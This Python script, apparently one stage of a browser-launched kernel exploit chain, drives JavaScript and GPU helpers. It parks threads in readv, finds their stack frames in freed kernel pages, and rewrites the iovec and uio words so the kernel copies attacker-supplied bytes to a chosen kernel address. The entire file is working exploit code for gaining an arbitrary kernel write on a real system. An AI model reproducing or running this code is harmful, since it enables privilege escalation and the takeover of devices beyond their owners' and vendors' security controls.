# fd14.py — 2026-12-19 09:10: THE PARKED THREAD'S OWN FRAME (pages of v63), from what page qu showed at 09:02.
#   What qu showed: 12 of 48 fresh thread stacks and 13 of 120 fresh pipe buffers came out of the freed pages, and NOT ONE page of
#   the table's six small growths — so a thread stack is the kernel page this chain can count on. A thread parked by readv(2) keeps
#   the whole of its transfer description IN its kernel stack page (13.60's family: the caller of kern_readv keeps the vectors
#   and the struct uio as its own locals): where to copy, how much, and whether the destination is a user or a kernel address.
#   Through the stale stack page those words are OURS: aim them at a kernel address with the "system buffer" flag, feed the pipe,
#   and the kernel copies our bytes there itself. readv (120), writev (121) and pipes were proved on qu at 09:05 (16 bytes moved
#   through two vectors; a pipe takes 65,520 bytes: its buffer is 64 KiB).
#   Rules kept: every pipe write at most 0x800 bytes; no read_memory from JavaScript; nothing that changes a mapping's path;
#   MAP_FIXED never; the frame is identified by its own content (OUR vector values) and read back before the thread is fed.
#   Steps: pipes N | park | scan | frame S | aim S ADDR LEN | fire [S] | peek S OFF LEN | base S | q
#          pipes2 N | big | scanb | aimb S ADDR LEN | fireb [S …]
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import fd13
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd14-state.json'
READV, WRITEV, PIPE, THR_CREATE, WRITE, READ = 120, 121, 42, 430, 4, 3
LEN0, LEN1 = 0x1234, 0x5678                 # the two vector lengths: they name the vectors' copy in the frame
ROOM = 0x20000
IOV, B0, B1, DATA, CTX0, STRIDE = 0x18000, 0x19000, 0x1a800, 0x1000, 0x2000, 0x800
KLO, KHI = 0xffffff8000000000, 0xffffffe000000000
COUNTS = (253, 509, 1021, 1024)        # vectors per group: the object is then exactly 0x1000 / 0x2000 / 0x4000 bytes, and 0x4030 (one class each)
ARRAY, BASE, CTX = 0x20000, 0x40000, 0x2000  # in the big room: the shared vector array; the numbers used as its bases; the contexts


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def run(code, label, timeout=60.0):
    v = L.js(code, label, timeout)
    say(json.dumps(v, ensure_ascii=False)[:6000])
    return v


JS_PIPES = r'''
var F = globalThis.zkF, N = %d, r, k, m, i, fds = [], bad = -1, refused = '';
for (k = 0; k < N; k += 120) {
  m = Math.min(120, N - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [42, [0, 0, 0, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; refused = r.r[i]; break; } fds.push(Number(r.r[i])); }
  if (bad >= 0) break;
}
return {made: fds.length, fds: fds, bad: bad, refused: refused};
'''

JS_PARK = r'''
var R = %d, TID = %d, n = 0, bad = -1, k, i, r, er = [], t0 = Date.now();
for (k = 0; k < %d; k += 12) {
  r = await zkOJob({c: Array.from({length: 12}, function (v, j) { return [430, [R + (k + j) * %d, TID, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});
  er.push(r.e.join(','));
  for (i = 0; i < 12; i++) { if (r.r[i] === '0') n++; else { bad = k + i; break; } }
  if (bad >= 0) break;
  await sleep(40);
}
return {n: n, bad: bad, e: er, ms: Date.now() - t0};
'''

JS_FIRE = r'''

var fds = [%s], src = %d, LEN = %d, r, k, m, i, out = [], t0 = Date.now();
for (k = 0; k < fds.length; k += 120) {
  m = Math.min(120, fds.length - k);
  r = await zkOJob({nd: 1, c: fds.slice(k, k + m).map(function (f) { return [4, [f + 1, src, LEN, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) out.push(r.r[i] === String(LEN) ? 'ok' : r.r[i]);
}
await sleep(300);
return {out: out, ms: Date.now() - t0};

'''


JS_SCANB = r"""
bufs();
var b, i, j, g, c, pairs, v, hits = [], LO = %dn, N = %dn;
function Q(x) { return x < 0x4000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x4000, true); }
for (b = 0; b < %d; b += 512) {
  c = [];
  for (i = 0; i < 512; i++) c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]);
  g = await gpu(c, 80000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: b, hits: hits};
  pairs = [];
  for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, (j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800), 0x800]);
  await transfer(pairs);
  for (i = 0; i < 512; i++) {
    v = Q(i * 0x40 + 48);
    if (v >= LO && v < LO + N * 0x10n && (v - LO) %% 0x10n === 0n && Q(i * 0x40 + 56) === 0x10n + ((v - LO) >> 4n)) hits.push([b + i, 0, Number((v - LO) >> 4n)]);
  }
  await sleep(20);
}
var R = {hits: hits};
globalThis.zkSB = R;
return R;
"""


def context(g, room, rfd):
    """the page's own thread context (registers at their offsets, rip = the syscall; ret wrapper, rsp = the child chain) with
    readv(rfd, the two vectors, 2) as the call the thread begins with"""
    c = bytearray(L.thread_context(room['CELL'], room['START'], g['wrap']))
    for off, val in ((0x78, READV), (0x48, rfd), (0x50, st['R2'] + IOV), (0x58, 2)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


def context_big(g, room, rfd, iovp, n):
    """the same context with readv(rfd, iovp, n)"""
    c = bytearray(L.thread_context(room['CELL'], room['START'], g['wrap']))
    for off, val in ((0x78, READV), (0x48, rfd), (0x50, iovp), (0x58, n)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


def page_words(sp):
    d = L.peek(sp, 0, 0x4000)
    open('/tmp/v19/work/console/fd14-%s-stack%d.bin' % (L.STAMP, sp), 'wb').write(d)
    return d, struct.unpack('<2048Q', d)


def kpage(q):
    """the kernel address of the stack page: the saved rsp of the parked thread, rounded down to its page"""
    K = q[0x3a68 // 8] & ~0x3fff
    if not (KLO <= K < KHI) or not (K <= q[0x3a60 // 8] < K + 0x4000) or not (K <= q[0x3a68 // 8] < K + 0x4000):
        raise SystemExit('the saved context does not name one kernel page: rsp %016x rbp %016x rip %016x' % (q[0x3a68 // 8], q[0x3a60 // 8], q[0x3a78 // 8]))
    return K


def find_frame(q, K):
    """the transfer description by its own content: the uio carries our two lengths as its remaining byte count and two vectors;
    the vectors' copy is in the same page (the kernel's own array) when a word of the page points at it"""
    r2 = st['R2']
    a = [i for i in range(2048 - 3) if q[i] == r2 + B0 and q[i + 1] == LEN0 and q[i + 2] == r2 + B1 and q[i + 3] == LEN1]
    c = [x for x in range(2048 - 6) if q[x + 4] == LEN0 + LEN1 and (q[x + 1] & 0xffffffff) == 2 and (q[x + 1] >> 32) <= 2
         and (q[x + 2] & 0xffffffff) <= 1 and (q[x + 2] >> 32) == 0 and KLO <= q[x] < KHI]
    u = [x for x in c if any(q[x] == K + 8 * i for i in a)]
    return a, u, c


def main():
    global st
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    st = load()
    say('fd14.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; module %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls'), ping.get('done')))
    assert ping.get('run') == '44:300', 'this script is for page qu (44:300)'
    g = L.gadgets()
    st['wrap'] = g['wrap']

    if step == 'pipes':
        n = int(sys.argv[2], 0)
        assert 1 <= n <= 36
        v = run(JS_PIPES % n, 'fd14 pipes %d' % n, 120.0)
        if v.get('threw') or v.get('bad', -1) >= 0 or v.get('made') != n:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:300])
        st['pfds'] = v['fds']
        save(st)
        say('pipes: %d made (descriptors %d…%d)' % (n, v['fds'][0], v['fds'][-1] + 1))
    elif step == 'park':
        n = len(st['pfds'])
        assert 1 <= n <= 36
        R2 = int(kwalk.real_send(dict(c=[], mm=[ROOM]), 'the room of the readv threads', 40.0)['ma'], 16)
        if not (R2 > 0):
            raise SystemExit('the room was refused')
        st['R2'] = R2
        room = L.thread_room(g)
        st['room'] = room
        iov = struct.pack('<4Q', R2 + B0, LEN0, R2 + B1, LEN1)
        L.write_mem(R2 + IOV, iov, 'the two vectors')
        assert L.pieces(R2 + IOV, 32) == iov, 'the vectors are not in memory as written'
        for i, rfd in enumerate(st['pfds']):
            L.write_mem(R2 + CTX0 + i * STRIDE, context(g, room, rfd), 'the context of thread %d (readv on %d)' % (i, rfd))
        v = run(JS_PARK % (R2 + CTX0, room['TID'], n, STRIDE), 'fd14 park: %d threads in readv' % n, 300.0)
        if v.get('threw') or v.get('bad', -1) >= 0:
            raise SystemExit('the threads stopped: %s' % json.dumps(v)[:300])
        st['threads'] = v['n']
        save(st)
        say('room %#x: %d contexts from %#x, the vectors at %#x; %d threads parked in readv (%d ms)' % (R2, n, R2 + CTX0, R2 + IOV, v['n'], v['ms']))
    elif step == 'scan':
        v = run(fd13.JS_SCAN % (g['wrap'] + 5, fd13.PAGES), 'fd14 scan (stacks in the freed set)', 120.0)
        if not isinstance(v, dict) or 'stk' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        old = json.load(open(fd13.STATE)).get('stack_pages', [])
        new = [p for p in v['stk'] if p not in old]
        st['all_stacks'], st['new_stacks'] = v['stk'], new
        save(st)
        say('STACKS %d: %s' % (len(v['stk']), v['stk']))
        say('NEW STACKS (readv threads) %d: %s   TABLE PAGES %d' % (len(new), new, len(v['hits'])))
    elif step == 'frame':
        sp = int(sys.argv[2], 0)
        d, q = page_words(sp)
        K = kpage(q)
        a, u, c = find_frame(q, K)
        fdnos = sorted(set(st['pfds']))
        small = [(8 * i, q[i]) for i in range(0x3a80 // 8, 2048) if q[i] < 64 and q[i] in fdnos]
        st.setdefault('frames', {})[str(sp)] = dict(K=K, aiov=a, uio=u, rfd=small[0][1] if len(small) == 1 else None)
        save(st)
        say('stack page %d is the kernel page %#x: rsp %016x rbp %016x rip %016x; +0x34b8 %016x' % (sp, K, q[0x3a68 // 8], q[0x3a60 // 8], q[0x3a78 // 8], q[0x34b8 // 8]))
        say('the vectors copied at qwords %s; the uio by its content at qwords %s; of those, pointing at the copy: %s' % (
            ['%#x' % (8 * i) for i in a], ['%#x' % (8 * x) for x in c], ['%#x' % (8 * x) for x in u]))
        for x in c:
            say('   candidate at +%#x: %s' % (8 * x, ' '.join('%016x' % q[x + j] for j in range(6))))
        say('   words above the saved context equal to one of our pipe descriptors: %s' % small[:8])
    elif step == 'aim':
        """the thread on stack page SP is aimed: ONE vector (ADDR, LEN), the "system buffer" flag, the remaining count LEN.
        The vectors go where the kernel's own copy is when that copy is in the page; otherwise a copy of our own is put at the
        free bottom of the page (+0x2000, far below the thread's stack pointer) and the uio is pointed at it"""
        sp = int(sys.argv[2], 0)
        a_addr, a_len = int(sys.argv[3], 0), int(sys.argv[4], 0)
        assert 0 < a_len <= 0x1000 and KLO <= a_addr < KHI
        f = st['frames'][str(sp)]
        assert len(f['uio']) == 1, 'the uio is not identified alone: copy %s, uio %s' % (f['aiov'], f['uio'])
        x = f['uio'][0]
        i = f['aiov'][0] if len(f['aiov']) == 1 else None
        d, q = page_words(sp)
        K = kpage(q)
        same = q[x + 4] == LEN0 + LEN1 and (q[x + 1] & 0xffffffff) == 2 and q[x + 2] == 0
        if i is not None:
            same = same and K == f['K'] and q[x] == K + 8 * i and q[i:i + 4] == (st['R2'] + B0, LEN0, st['R2'] + B1, LEN1)
        assert same, 'the frame is not as it was read'
        say('before: uio %s' % ' '.join('%016x' % q[x + j] for j in range(6)))
        if i is None:
            i = 0x2000 // 8
            if any(q[i:i + 4]):
                raise SystemExit('the bottom of the page is not free')
            L.poke(sp, 0x2000, struct.pack('<4Q', a_addr, a_len, 0, 0))
        else:
            L.poke(sp, 8 * i, struct.pack('<4Q', a_addr, a_len, 0, 0))
        L.poke(sp, 8 * x, struct.pack('<QQQQQ', K + 8 * i, 2 << 32 | 1, 0, q[x + 3], a_len))
        d, q = page_words(sp)
        ok = q[i:i + 2] == (a_addr, a_len) and q[x] == K + 8 * i and q[x + 1] == (2 << 32 | 1) and q[x + 2] == 0 and q[x + 4] == a_len
        f['aim'] = dict(addr=a_addr, len=a_len, ok=ok, iov=8 * i, uio=8 * x)
        save(st)
        say('after:  vectors at +%#x %s; uio at +%#x %s — %s' % (8 * i, ' '.join('%016x' % q[i + j] for j in range(2)), 8 * x, ' '.join('%016x' % q[x + j] for j in range(6)),
                                                  'AS WRITTEN' if ok else 'NOT AS WRITTEN — do not feed'))
        if not ok:
            raise SystemExit('the frame did not take the write: nothing is fed')
    elif step == 'fire':
        """the aimed threads are fed: LEN bytes into each one's pipe; the kernel then copies them where the frame says"""
        only = [int(sys.argv[2], 0)] if len(sys.argv) > 2 else sorted(int(k) for k in st['frames'] if st['frames'][k].get('aim', {}).get('ok'))
        assert only, 'no aimed thread'
        lens = {st['frames'][str(k)]['aim']['len'] for k in only}
        assert len(lens) == 1, 'the aimed threads want different lengths: %s' % lens
        ln = lens.pop()
        data = bytes((0xa0 ^ (st['frames'][str(only[0])]['aim']['addr'] >> (8 * j)) & 0xff) for j in range(8)) * (ln // 8)
        L.write_mem(st['R2'] + DATA, data, 'the bytes for %#x' % st['frames'][str(only[0])]['aim']['addr'])
        for sp in only:
            assert st['frames'][str(sp)]['rfd'] is not None, 'the pipe of page %d is not known' % sp
        fds = [st['frames'][str(sp)]['rfd'] for sp in only]
        v = run(JS_FIRE % (', '.join(str(x) for x in fds), st['R2'] + DATA, ln), 'fd14 fire: %d fed' % len(fds), 60.0)
        say('fed: %s' % v.get('out'))
    elif step == 'pipes2':
        n = int(sys.argv[2], 0)
        assert n % len(COUNTS) == 0 and 0 < n <= 96
        v = run(JS_PIPES % n, 'fd14 pipes2 %d' % n, 120.0)
        if v.get('threw') or v.get('bad', -1) >= 0 or v.get('made') != n:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:300])
        st['pfds2'] = st.get('pfds2', []) + v['fds']
        save(st)
        say('pipes for the big reads: %d made (descriptors %d…%d)' % (n, v['fds'][0], v['fds'][-1] + 1))
    elif step == 'big':
        """one thread per pipe of pipes2, each parked in readv with the count of its group; every thread's first vector is its own
        number (the shared array is read from entry t), so a page of the object names its thread"""
        fds = st['pfds2']
        n = len(fds)
        per = n // len(COUNTS)
        R3 = int(kwalk.real_send(dict(c=[], mm=[0x80000]), 'the room of the big reads', 40.0)['ma'], 16)
        if not (R3 > 0):
            raise SystemExit('the room was refused')
        st['R3'] = R3
        room = st['room']
        arr = b''.join(struct.pack('<QQ', R3 + BASE + e * 0x10, 0x10 + e) for e in range(n + max(COUNTS)))
        for off in range(0, len(arr), 0x800):
            L.write_mem(R3 + ARRAY + off, arr[off:off + 0x800], 'the vector array +%#x' % off)
        assert L.pieces(R3 + ARRAY, 64) == arr[:64], 'the array is not in memory as written'
        for t, rfd in enumerate(fds):
            cnt = COUNTS[t // per]
            L.write_mem(R3 + CTX + t * STRIDE, context_big(g, room, rfd, R3 + ARRAY + t * 0x10, cnt), 'the context of thread %d (readv of %d vectors)' % (t, cnt))
        v = run(JS_PARK % (R3 + CTX, room['TID'], n, STRIDE), 'fd14 big: %d threads, counts %s' % (n, ' x '.join(str(per) for c in COUNTS)), 300.0)
        if v.get('threw') or v.get('bad', -1) >= 0:
            raise SystemExit('the threads stopped: %s' % json.dumps(v)[:300])
        st['big'] = dict(threads=v['n'], per=per)
        save(st)
        say('room %#x: %d threads parked in readv of %s vectors' % (R3, v['n'], ', '.join(str(c) for c in COUNTS)))
    elif step == 'scanb':
        v = run(JS_SCANB % (st['R3'] + BASE, st['big']['threads'], fd13.PAGES), 'fd14 scanb (the objects of the big reads in the freed set)', 120.0)
        if not isinstance(v, dict) or 'hits' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        st['big_pages'] = v['hits']
        save(st)
        say('OBJECT PAGES %d: %s   (page, thread, its vectors)' % (len(v['hits']), [(h[0], h[2], COUNTS[h[2] // st['big']['per']]) for h in v['hits']]))
    elif step == 'aimb':
        """the thread whose object begins on stack-like page SP: ONE vector (ADDR, LEN), the "system buffer" flag, one vector,
        the remaining count LEN — all in the first 0x40 bytes of the object's page"""
        sp, a_addr, a_len = int(sys.argv[2], 0), int(sys.argv[3], 0), int(sys.argv[4], 0)
        assert 0 < a_len <= 0x1000 and KLO <= a_addr < KHI
        t = [h[2] for h in st['big_pages'] if h[0] == sp]
        assert len(t) == 1, 'page %d is not the first page of one object' % sp
        t = t[0]
        d = L.peek(sp, 0, 0x40)
        q = struct.unpack('<8Q', d)
        assert q[6] == st['R3'] + BASE + t * 0x10 and q[7] == 0x10 + t and (q[1] & 0xffffffff) == COUNTS[t // st['big']['per']] and q[1] >> 32 == 0, 'the object is not as it was read: %s' % ['%016x' % x for x in q]
        say('before: %s' % ' '.join('%016x' % x for x in q))
        L.poke(sp, 8, struct.pack('<QQ', 2 << 32 | 1, q[2]))
        L.poke(sp, 0x18, struct.pack('<Q', a_len))
        L.poke(sp, 0x30, struct.pack('<2Q', a_addr, a_len))
        d = L.peek(sp, 0, 0x40)
        q = struct.unpack('<8Q', d)
        ok = q[1] == (2 << 32 | 1) and q[3] == a_len and q[6] == a_addr and q[7] == a_len
        st.setdefault('aims', {})[str(sp)] = dict(t=t, rfd=st['pfds2'][t], addr=a_addr, len=a_len, ok=ok)
        save(st)
        say('after:  %s — %s' % (' '.join('%016x' % x for x in q), 'AS WRITTEN' if ok else 'NOT AS WRITTEN — do not feed'))
        if not ok:
            raise SystemExit('the object did not take the write: nothing is fed')
    elif step == 'fireb':
        only = [int(sys.argv[2], 0)] if len(sys.argv) > 2 else sorted(int(k) for k in st['aims'] if st['aims'][k].get('ok'))
        assert only, 'no aimed thread'
        lens = {st['aims'][str(k)]['len'] for k in only}
        assert len(lens) == 1, 'the aimed threads want different lengths: %s' % lens
        ln = lens.pop()
        data = bytes((0xa0 ^ (st['aims'][str(only[0])]['addr'] >> (8 * j)) & 0xff) for j in range(8)) * (ln // 8)
        L.write_mem(st['R2'] + DATA, data, 'the bytes for %#x' % st['aims'][str(only[0])]['addr'])
        fds = [st['aims'][str(k)]['rfd'] for k in only]
        v = run(JS_FIRE % (', '.join(str(x) for x in fds), st['R2'] + DATA, ln), 'fd14 fireb: %d fed' % len(fds), 60.0)
        say('fed: %s' % v.get('out'))
    elif step == 'peek':
        sp, off, ln = int(sys.argv[2], 0), int(sys.argv[3], 0), int(sys.argv[4], 0)
        d = L.peek(sp, off, ln)
        open('/tmp/v19/work/console/fd14-%s-peek%d-%x.bin' % (L.STAMP, sp, off), 'wb').write(d)
        q = struct.unpack('<%dQ' % (ln // 8), d)
        for k in range(0, len(q), 4):
            say('   +%#06x: %s' % (off + 8 * k, ' '.join('%016x' % x for x in q[k:k + 4])))
    elif step == 'base':
        sp = int(sys.argv[2], 0)
        d = L.peek(sp, 0, 0x4000)
        say('the select thread\'s stack page %d is at %#x' % (sp, fd13.stack_base(d, g['wrap'])))
    else:
        raise SystemExit('steps: pipes N | park | scan | frame S | aim S ADDR LEN | fire [S] | peek S OFF LEN | base S | pipes2 N | big | scanb | aimb S ADDR LEN | fireb [S]')


if __name__ == '__main__':
    main()
